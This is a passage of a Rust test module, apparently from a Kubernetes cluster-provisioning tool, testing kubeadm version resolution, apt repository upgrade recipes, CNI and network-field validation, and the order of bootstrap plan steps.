            kubeadm_version_arg(Some("1.34"), None),
            Some("v1.34".into())
        );
        // Still never faked to `.0` — the original reason stands: on the
        // golden this was first measured, kubeadm is 1.34.12 and
        // `preseed_k8s_images` cached v1.34.12 images, so v1.34.0 would make
        // kubeadm want images the node does not have.
        assert_ne!(
            kubeadm_version_arg(Some("1.34"), Some("1.34.12")),
            Some("v1.34.0".into())
        );
        // What changed: the patch comes FROM THE NODE. The request used to
        // resolve to `None` and reach kubeadm as nothing, which is how
        // `spec.k8sVersion` became a field that changed no cluster.
        assert_eq!(
            kubeadm_version_arg(Some("1.34"), Some("1.34.12")),
            Some("v1.34.12".into())
        );
        // A full semver is the operator pinning a patch, and travels through
        // whatever the node has — that disagreement is the operator's to make.
        assert_eq!(
            kubeadm_version_arg(Some("1.34.12"), Some("1.34.9")),
            Some("v1.34.12".into())
        );
        // Node unknown, or node on another minor: no number is invented, and
        // the mismatch is refused by `check_requested_version_installed`
        // before this is read.
        assert_eq!(kubeadm_version_arg(Some("1.34"), None), None);
        assert_eq!(kubeadm_version_arg(Some("1.34"), Some("1.37.1")), None);
        // Nothing asked: kubeadm uses its own version, as before.
        assert_eq!(kubeadm_version_arg(None, Some("1.37.1")), None);
    }

    /// The honest half of the `spec.k8sVersion` fix: a node that cannot
    /// satisfy the request is refused BY NAME, with the version it actually
    /// has in the message, instead of quietly bootstrapping that version.
    #[test]
    fn a_host_on_another_minor_is_refused_by_name() {
        // Agreement at minor level is enough: the apt repo only exists at
        // minor granularity, so the patch is whatever it publishes today.
        assert!(check_requested_version_installed("cp1", Some("1.37"), Some("1.37.1")).is_ok());
        assert!(check_requested_version_installed("cp1", Some("1.37.1"), Some("1.37.4")).is_ok());
        // Nothing asked for: nothing to disagree with.
        assert!(check_requested_version_installed("cp1", None, Some("1.37.1")).is_ok());
        assert!(check_requested_version_installed("cp1", None, None).is_ok());

        // The bug, as an assertion: 1.35 asked, 1.37 golden.
        let e = check_requested_version_installed("w2", Some("1.35"), Some("1.37.1"))
            .expect_err("a 1.37 node must not silently serve a 1.35 request");
        let msg = e.to_string();
        assert!(msg.contains("w2"), "{msg}");
        assert!(msg.contains("1.35"), "{msg}");
        assert!(msg.contains("1.37.1"), "{msg}");
        // And it names both ways out, including the one the operator is most
        // likely to want.
        assert!(msg.contains("vm image build"), "{msg}");

        // Unreadable version is "unknown", never "fine".
        assert!(check_requested_version_installed("cp1", Some("1.37"), None).is_err());
    }

    /// B2: a MINOR upgrade has to move the apt repository, and a PATCH upgrade
    /// inside the same minor must not touch it. Asserted on the recipe the
    /// upgrade path runs, which is the same one `prepare_host` runs.
    #[test]
    fn a_minor_upgrade_targets_the_new_minors_repository() {
        use super::super::k8s_recipes::k8s_repo_recipe;
        // Target 1.38.0 — the repo recipe must want v1.38, and must NOT be
        // satisfied by a host still pointing at v1.37.
        let r = k8s_repo_recipe("1.38.0");
        assert!(r.apply.contains("core:/stable:/v1.38/deb/"), "{}", r.apply);
        assert!(r.check.contains("core:/stable:/v1.38/deb/"), "{}", r.check);
        assert!(
            !r.check.contains("v1.37"),
            "the check must name the TARGET minor: {}",
            r.check
        );
        // The check is `grep -qF` on the full fragment, so `v1.3` cannot match
        // `v1.37` and the dots are not read as a regex.
        assert!(r.check.contains("grep -qF"), "{}", r.check);
        // And the apply has to be re-runnable: the keyring already exists on
        // any node that ever had a repo configured, and `gpg --dearmor -o`
        // refuses to overwrite without `--yes`.
        assert!(r.apply.contains("--yes"), "{}", r.apply);
        assert!(
            r.apply.contains("mkdir -p -m 755 /etc/apt/keyrings"),
            "{}",
            r.apply
        );
    }

    /// One resolver, two consumers, opposite shapes — the invariant #848 left
    /// implicit. The apt repo path only exists at minor level, so it truncates;
    /// kubeadm demands a full semver, so it keeps one; and when the operator
    /// pinned nothing, kubeadm is told nothing rather than handed the engine's
    /// default. Asserting the two directions together is what keeps a future
    /// change from "fixing" one of them back into the other's bug.
    #[test]
    fn the_resolver_still_owns_the_repo_path_while_kubeadm_opts_out() {
        use super::super::k8s_recipes::{k8s_repo_version, resolve_k8s_version};
        // No version asked: the repo gets the engine's default, concrete.
        let resolved = resolve_k8s_version(None);
        assert_eq!(
            k8s_repo_version(&resolved),
            format!("stable:/v{}", super::super::vmimage::DEFAULT_K8S_VERSION)
        );
        // …and kubeadm gets nothing, so it uses the version the golden
        // installed instead of a number the engine invented for it.
        assert_eq!(kubeadm_version_arg(None, Some("1.37.1")), None);
        // A patch version: the repo truncates (it only exists at minor level),
        // kubeadm keeps it whole. Same input, opposite shapes, one resolver.
        assert_eq!(k8s_repo_version("1.34.12"), "stable:/v1.34");
        assert_eq!(
            kubeadm_version_arg(Some("1.34.12"), None),
            Some("v1.34.12".into())
        );
        // And a minor-only request now reaches kubeadm too, resolved from the
        // node — the third shape, which used to be silently dropped.
        assert_eq!(
            kubeadm_version_arg(Some("1.34"), Some("1.34.12")),
            Some("v1.34.12".into())
        );
    }

    /// The generated `--config` carried the identical bug, because it took the
    /// raw `spec.k8sVersion` and prepended `v` itself.
    #[test]
    fn the_generated_kubeadm_config_uses_the_same_resolution() {
        let etcd = ["https://10.0.1.1:2379".to_string()];
        let resolved = kubeadm_version_arg(Some("1.34"), Some("1.34.12"));
        let yaml = kubeadm_config::render_init_config(&kubeadm_config::InitConfig {
            k8s_version: resolved.as_deref(),
            control_plane_endpoint: "10.0.0.1:6443",
            pod_subnet: "10.244.0.0/16",
            service_subnet: "10.96.0.0/12",
            cri_socket: DELONIX_CRI_SOCKET,
            etcd_endpoints: &etcd,
            kube_proxy: "iptables",
        })
        .expect("a config for external etcd");
        // REWRITTEN with the B1 fix. This test used to assert «no
        // `kubernetesVersion` at all, rather than an invalid one», which was
        // the right call while a minor-only request resolved to `None` — but
        // it is also exactly the silence B1 is about: the generated config
        // said nothing about the version the manifest had asked for.
        //
        // The two reasons the old assertions encoded both survive, as the two
        // negatives below: never the bare minor (kubeadm refuses `v1.34`), and
        // never an invented patch (`v1.34.0` would ask for images the golden
        // does not have). What changed is that the THIRD option is no longer
        // "say nothing" but "say what the node actually has".
        assert!(yaml.contains("kubernetesVersion: v1.34.12"), "{yaml}");
        assert!(!yaml.contains("kubernetesVersion: v1.34\n"), "{yaml}");
        assert!(!yaml.contains("v1.34.0"), "{yaml}");
    }

    /// A CNI the engine does not know used to install nothing and say nothing.
    ///
    /// This test used to use `"calico"` as the unknown value — `calico` is now
    /// a profile this engine installs, so the test would have kept passing for
    /// the WRONG reason (it was asserting the code, and `calico` now gets a
    /// different, also-refusing code). The unknown value has to be one that is
    /// genuinely unknown.
    #[test]
    fn an_unknown_cni_is_refused_by_name() {
        let spec = ClusterSpec {
            cni: "weave".into(),
            ..spec_ssh_1cp()
        };
        let err = validate(&spec).unwrap_err();
        assert_eq!(err.number(), 1701, "{err}");
        assert!(err.to_string().contains("weave"), "{err}");
        // And it lists the ones that DO exist, rather than only saying no.
        for p in ["cilium", "calico", "flannel", "none"] {
            assert!(err.to_string().contains(p), "{p} not offered: {err}");
        }
    }

    /// `cilium` passed D7 this campaign and is now the `Supported` default, so a
    /// plain `cni: cilium` resolves through the whole-spec manifest path with
    /// `experimental: false` — no opt-in needed. The DX-1705 gate and the
    /// `Support::Experimental` variant stay in the code as the DORMANT mechanism
    /// for the next profile that ships unmeasured (see
    /// `net_profiles::every_addon_profile_is_supported_and_needs_no_opt_in`);
    /// this is the inverse of the old whole-spec refusal test, and would start
    /// failing the day a profile is marked `Experimental` again — the reminder
    /// to re-add the refusal coverage on this path too. The per-field logic has
    /// its own tests in `cmd::net_profiles`.
    #[test]
    fn a_supported_profile_resolves_through_the_manifest_path_without_opt_in() {
        let spec = ClusterSpec {
            cni: "cilium".into(),
            ..spec_ssh_1cp()
        };
        assert!(
            validate(&spec).is_ok(),
            "cilium without opt-in: {:?}",
            validate(&spec).err()
        );
        // The opt-in is still accepted (a no-op now), so a manifest that set it
        // while cilium was experimental keeps resolving.
        let opted_in = ClusterSpec {
            cni: "cilium".into(),
            network: NetworkBlock {
                experimental: true,
                ..Default::default()
            },
            ..spec_ssh_1cp()
        };
        assert!(
            validate(&opted_in).is_ok(),
            "{:?}",
            validate(&opted_in).err()
        );
    }

    /// `spec.network` is only read by a profile that reads it. A knob left on
    /// `cni: none` would be dropped in silence, and a dropped network setting
    /// is indistinguishable from an honoured one until the traffic fails.
    #[test]
    fn a_network_knob_on_a_profileless_cluster_is_refused() {
        let spec = ClusterSpec {
            cni: "none".into(),
            network: NetworkBlock {
                mtu: Some(1400),
                ..Default::default()
            },
            ..spec_ssh_1cp()
        };
        let err = validate(&spec).unwrap_err();
        assert_eq!(err.number(), 1702, "{err}");
        assert!(err.to_string().contains("mtu"), "{err}");
    }

    /// The schema's `enum` and the code's list cannot drift. A hardcoded
    /// literal in the `#[schemars]` attribute is the only way to express it
    /// (the attribute takes no expressions), so this is what keeps it true.
    #[test]
    fn the_published_schema_offers_the_same_cni_values_as_the_code() {
        let schema = serde_json::to_value(schemars::schema_for!(ClusterSpec)).unwrap();
        let from_schema = schema["properties"]["cni"]["enum"]
            .as_array()
            .expect("spec.cni has to carry an enum, or an editor validates a typo as fine")
            .iter()
            .map(|v| v.as_str().unwrap().to_string())
            .collect::<Vec<_>>();
        assert_eq!(from_schema, CNI_CHOICES.to_vec());
    }

    /// The `spec.network` field list and the struct cannot drift: a field in
    /// the struct and not the allowlist is warned about as "unknown" in every
    /// manifest that sets it, and a field in the allowlist and not the struct
    /// is accepted and then ignored.
    #[test]
    fn net_profiles_block_fields_match_the_struct() {
        // The struct's serde names with a value each type accepts. There is
        // no reflection for this, so the list IS the test — and every entry
        // is deserialized, because a rename typo in the struct would make the
        // field silently inert while still appearing in the allowlist.
        let from_struct = [
            ("dataplane", "vxlan"),
            ("kubeProxy", "ipvs"),
            ("mtu", "1400"),
            ("nodeMtu", "1500"),
            ("ipFamily", "ipv4"),
            ("interface", "eth0"),
            ("multus", "true"),
            ("hubble", "true"),
            ("experimental", "true"),
            ("offline", "true"),
        ];
        let mut a: Vec<&str> = from_struct.iter().map(|(k, _)| *k).collect();
        let mut b: Vec<&str> = CLUSTER_NETWORK_FIELDS.to_vec();
        a.sort_unstable();
        b.sort_unstable();
        assert_eq!(a, b);
        for (f, v) in from_struct {
            let block: NetworkBlock = serde_yaml::from_str(&format!("{f}: {v}"))
                .unwrap_or_else(|e| panic!("{f}: {v} did not deserialize: {e}"));
            // And it actually LANDED — a field that parses into the default
            // is a field that does nothing.
            let json = serde_json::to_value(
                serde_yaml::from_str::<serde_yaml::Value>(&format!("{f}: {v}")).unwrap(),
            )
            .unwrap();
            assert!(json.get(f).is_some(), "{f}");
            let _ = block;
        }
        // The one that matters most, checked by value rather than by parse:
        // `kubeProxy` is renamed, so a serde typo there is invisible to a
        // round-trip that only asserts "it parsed".
        let b: NetworkBlock = serde_yaml::from_str("kubeProxy: ipvs\nnodeMtu: 9000").unwrap();
        assert_eq!(b.kube_proxy.as_deref(), Some("ipvs"));
        assert_eq!(b.node_mtu, Some(9000));
    }

    /// The plan of a one-node default-CNI cluster announces the CNI step, and
    /// the wait only when it is asked for: the line the old plan printed
    /// unconditionally, for a step that never ran without `--copy-kubeconfig`.
    #[test]
    fn the_plan_announces_only_the_steps_that_run() {
        let spec = spec_ssh_1cp();
        let waiting = super::super::po::t("Waiting for all nodes to be Ready");
        let installing = super::super::po::t("Installing the default CNI (bridge, single node)");
        let with_wait = bootstrap_plan(&spec, true);
        assert!(with_wait.iter().any(|l| l == installing), "{with_wait:?}");
        assert!(with_wait.iter().any(|l| l == waiting), "{with_wait:?}");
        let without = bootstrap_plan(&spec, false);
        assert!(!without.iter().any(|l| l == waiting), "{without:?}");
    }

    /// DX-6704 tells the operator to look with `delonix cluster --name <name> -n
    /// <ns> describe daemonset <ds>`, and that passthrough resolves the
    /// CACHED kubeconfig. Fetched at the END of the bootstrap — after the
    /// pod-network install and after the readiness wait — the file does not
    /// exist yet at the moment the error is printed, so the advice answered
    /// DX-1000 «no kubeconfig for cluster» instead. Measured 2026-10-20 on a
    /// 3-control-plane + 2-worker flannel cluster: DX-6704 after 420s, and
    /// the cluster directory held only the two SSH keys and
    /// `network-profile.json`.
    ///
    /// So the order is the contract, not an accident of where the push sits:
    /// the kubeconfig is announced (and fetched) BEFORE anything that can
    /// fail with advice that needs it.
    #[test]
    fn the_kubeconfig_is_fetched_before_anything_that_can_fail_needing_it() {
        let spec = ClusterSpec {
            network: NetworkBlock {
                experimental: true,
                ..Default::default()
            },
            ..spec_ssh_cp_and_worker("flannel")
        };
        let plan = bootstrap_plan(&spec, true);
        let at = |needle: &str| {
            plan.iter()
                .position(|l| l == needle)
                .unwrap_or_else(|| panic!("{needle:?} is not in the plan: {plan:?}"))
        };
        let fetching = at(super::super::po::t("Fetching kubeconfig"));
        let init = at(super::super::po::t(
            "Bootstrapping control-plane (kubeadm init)",
        ));
        let installing = at(&super::super::po::tf(
            "Installing the {cni} pod network",
            &[("cni", "flannel")],
        ));
        let waiting = at(super::super::po::t("Waiting for all nodes to be Ready"));
        // After the init, because `admin.conf` does not exist before it.
        assert!(init < fetching, "{plan:?}");
        // Before the two steps whose failures name it.
        assert!(fetching < installing, "{plan:?}");
        assert!(fetching < waiting, "{plan:?}");
    }

    /// Reverting `no_cached_kubeconfig` to its old payload renders
    /// `no such no cached kubeconfig for cluster "lab" — nothing to ask`.
    #[test]
    fn a_cluster_without_a_cached_kubeconfig_reads_as_a_noun() {
        let e = no_cached_kubeconfig("lab");
        super::super::util::assert_reads_as_a_noun(&e);
        assert_eq!(
            e.to_string(),
            "no such cached kubeconfig for cluster \"lab\" — nothing to ask"
        );
    }
}
